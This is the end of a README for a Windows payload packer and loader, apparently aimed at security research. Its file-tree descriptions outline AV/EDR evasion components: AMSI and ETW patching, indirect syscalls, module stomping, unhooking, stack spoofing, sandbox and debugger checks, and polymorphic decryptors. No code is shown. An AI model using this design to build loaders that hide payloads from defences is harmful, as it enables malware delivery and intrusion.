│   ├── Crypto.c/h           — CompoundEncrypt inner cipher (XOR+ROL+ADD+XOR)
│   ├── DecoyImports.c/h     — synthetic benign .idata for the packed output (Builder Phase 11.5)
│   ├── DecryptorStub.asm    — 34-byte polymorphic decryptor template
│   ├── EntropyCodec.c/h     — byte→two-symbol entropy shaping of the .rsrc payload (Builder + Stub)
│   ├── MutationEngine.c/h   — per-build ASM decryptor mutation (Builder)
│   ├── NtApi.c/h            — NT pointer table (NtApi.c Builder-side; Stub binds via StubNtApi.c/HellsHall)
│   ├── OpsecFlags.h         — OPSEC_FLAG_* + EVASION_FLAG_* + PAYLOAD_FLAG_* bits
│   ├── PeBuilder.c/h        — v2 resource inject (random RCDATA id, no RT_RCDATA marker patching; StubMorph still patches the PE)
│   ├── StubMorph.c/h        — pack-time PE morph: timestamp, section-name profiles, Rich strip, island+tag randomize (Builder only)
│   ├── RunPE.c/h            — in-process PE map (IAT incl. forwarded exports, relocs, DllMain / EXE EP)
│   ├── PayloadFormat.h     — v2 footer + PAYLOAD_METADATA_V2 (Builder + Stub)
│   ├── PayloadEnvelope.c/h — footer/record parser + AAD verification (Builder + Stub)
│   └── PayloadAead.c/h     — RFC 8439 ChaCha20-Poly1305 (Builder + Stub)
├── Stub/                    — CRT-free runtime; Release|x64 → stub_v0.bin .. stub_v19.bin
│   ├── Stub.cpp             — EntryPoint → Loader_* phases; POLY_VARIANT OPSEC order
│   ├── PolyIslands.c        — marker-bracketed NOP pads + per-variant decoy blob
│   ├── ApiHashing.cpp/h     — Djb2 hash cache, GetProcAddressH, GetModuleHandleH
│   ├── Common.c/h           — custom_memcpy/memset/memcmp; LOADER_EXIT (Release→0)
│   ├── Evasion.cpp/h        — HammerDelay + RunChecks (sandbox / debugger)
│   ├── HellsHall.asm        — indirect syscall + synthetic-frame RSP pivot (ABI/layout fixed; shapes vary with POLY_SEED)
│   ├── ModuleStomping.c/h   — ModuleStomp_Alloc / ModuleOverload_Alloc
│   ├── Opsec.c/h            — ETW patch, AMSI patch, PEB spoof
│   ├── Payload.c/h          — EnumResourceNamesW payload lookup, footer parse, control AEAD, decompress
│   ├── StubNtApi.c          — Sys_Nt* wrappers → HellsHall
│   ├── Structs.h            — NT structs (no DDK)
│   ├── Syscalls.c/h         — FreshyCalls SSN sort, syscall;ret trampoline in ntdll .text
│   ├── TlsCallback.c        — pre-EP anti-debug, sets a flag (EntryPoint decides)
│   ├── Unhooker.c/h         — optional \KnownDlls\ .text restore (--unhook / --unhook-all)
│   ├── StackSpoof.c/h       — gadget pool + per-call synthetic stack configs
│   └── gen_order_file.ps1   — per-binary /ORDER function shuffle (BeforeTargets=Link)
├── tests/                  — functional PowerShell suite, AEAD vectors, test payloads
└── GUI/                     — native dashboard over Builder.exe (Win32 + OpenGL3 + Dear ImGui, no deps)
    ├── src/                 — app state, services (ArgBuilder/Runner/stores), screens, theme, JSON parser
    ├── third_party/imgui/   — Dear ImGui sources (vendored)
    └── tests/               — console unit-test runner (plain asserts, no framework)
```

</details>

---

## Dependencies

- Windows 10/11 x64 target
- Visual Studio 2022 (MSVC v143) — no external libraries
- Stub: zero CRT dependency (`/NODEFAULTLIB`), no `malloc`/`free`; shared C files may include standard headers, but `memset`/`memcpy` resolve to `Stub/Common.c`

---

**Maintained by: Razz** | Built for opsec-conscious security research and fun

*Assistance in implementation done with Claude Code and Kimi K3*

---

## License

[MIT](LICENSE) — authorized use only. See `LICENSE` for the full disclaimer.
